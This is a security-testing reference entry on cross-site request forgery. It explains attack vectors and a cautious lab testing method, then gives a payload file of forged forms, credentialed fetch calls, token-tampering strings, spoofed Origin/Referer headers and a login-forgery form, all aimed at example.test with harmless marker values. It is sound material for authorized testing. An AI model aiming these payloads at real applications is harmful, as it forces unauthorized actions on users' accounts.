<!-- status: done -->
## WEB-HUNT-57 · Cross-Site Request Forgery (CSRF) {#web-hunt-57}

> **Source — OWASP-Hunting v1.0.2** · repo category `CSRF` · group *Browser & protocol*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]
>
> **SRB topic:** [WEB-CLI-02 · CSRF](#web-cli-02)

### In plain English [SRB]
The browser sends the victim's cookies with a cross-site request and the app accepts the state change — no response-reading needed.

### Description
CSRF occurs when a browser sends ambient credentials with a cross-site request and the application accepts an unauthorized state change. CORS response readability is not required for a CSRF attack.

### Common Attack Vectors
- HTML forms and state-changing GET endpoints
- Missing, reused or incorrectly session-bound CSRF tokens
- Login CSRF and account-linking flows
- Simple content types accepted by JSON endpoints
- Origin/Referer validation and SameSite cookie behavior
- Method overrides and double-submit cookie implementations

### Testing Approach
Use two controlled accounts and a separate test origin. Start with a harmless profile-preference change and verify persisted state in a fresh authenticated read. Run browser fixtures from the separate origin; a proxy replay does not establish that a browser will send the same cookies or headers. Check SameSite and third-party cookie behavior in the browser under test. Origin and Referer header fragments are proxy controls; JavaScript cannot freely set these forbidden headers.

Capture a valid request first, then omit or mutate its CSRF defenses individually. A missing token is a finding only when an unauthorized browser-triggered action succeeds. For double-submit cookies, separately assess whether an attacker can set the cookie used in the comparison. Never change recovery addresses, passwords or real payment details.

### References
- [OWASP CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>csrf-payloads.txt</code> — 48 lines [OWASP-Hunting]</summary>

~~~~text
# CSRF Testing Payloads

# Form-urlencoded POST: submit manually from the separate test origin
<form action="https://app.example.test/profile/preferences" method="POST"><input name="displayName" value="csrf-form-marker"><button type="submit">Run profile test</button></form>

# State-changing GET: requires endpoint support and browser cookies in the navigation context
<a href="https://app.example.test/profile/preferences?displayName=csrf-get-marker">Run GET preference test</a>
<form action="https://app.example.test/profile/preferences" method="GET"><input name="displayName" value="csrf-get-form"><button>Run GET form test</button></form>

# Multipart form without files: test whether the same route accepts this simple content type
<form action="https://app.example.test/profile/preferences" method="POST" enctype="multipart/form-data"><input name="displayName" value="csrf-multipart-marker"><button>Run multipart test</button></form>

# text/plain JSON-shaped form: produces {"displayName":"csrf-plain-marker","padding":"="}
<form action="https://app.example.test/profile/preferences" method="POST" enctype="text/plain"><input name='{"displayName":"csrf-plain-marker","padding":"' value='"}'><button>Run plain-text test</button></form>

# Simple fetch request: response may be unreadable, but independently inspect persisted test-account state
fetch('https://app.example.test/profile/preferences',{method:'POST',credentials:'include',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'displayName=csrf-fetch-marker'});
fetch('https://app.example.test/profile/preferences',{method:'POST',credentials:'include',headers:{'Content-Type':'text/plain'},body:JSON.stringify({displayName:'csrf-text-marker'})});

# Token replacement fragments: use the actual parameter name, one case per request
csrf_token=
csrf_token=csrf-invalid-marker
csrf_token=null
csrf_token[]=csrf-array-marker
csrf_token=csrf-first-marker&csrf_token=csrf-second-marker
csrf_token=LAB_OTHER_SESSION_CSRF_TOKEN

# Header-based defense negative controls: proxy mutations, not browser-settable arbitrary headers
X-CSRF-Token: csrf-invalid-header-marker
X-XSRF-Token: csrf-other-session-marker
Origin: https://csrf-origin.example.test
Origin: https://app.example.test.csrf-origin.example.test
Referer: https://csrf-origin.example.test/form

_method=PATCH&displayName=csrf-method-patch
_method=PUT&displayName=csrf-method-put

<iframe sandbox="allow-forms allow-scripts" srcdoc="<form action='https://app.example.test/profile/preferences' method='POST'><input name='displayName' value='csrf-opaque-marker'><button>Run opaque-origin test</button></form>"></iframe>

<form action="https://app.example.test/session/login" method="POST"><input name="username" value="csrf-lab-user"><input name="password" type="password" placeholder="LAB_PASSWORD"><button>Run login binding test</button></form>

Cookie: csrf_lab=csrf-cookie-marker
csrf_lab=csrf-cookie-marker&displayName=csrf-double-submit-marker

# SameSite matrix: repeat the harmless form with Strict, Lax and None; Secure test cookies.
Set-Cookie: csrf_session=LAB_STRICT_COOKIE; Path=/; Secure; HttpOnly; SameSite=Strict
Set-Cookie: csrf_session=LAB_LAX_COOKIE; Path=/; Secure; HttpOnly; SameSite=Lax
Set-Cookie: csrf_session=LAB_NONE_COOKIE; Path=/; Secure; HttpOnly; SameSite=None
~~~~

</details>

### Sources
OWASP-Hunting v1.0.2 — repo category `CSRF` (README + csrf-payloads.txt), MIT-licensed. Cross-ref: WEB-CLI-02 · CSRF.
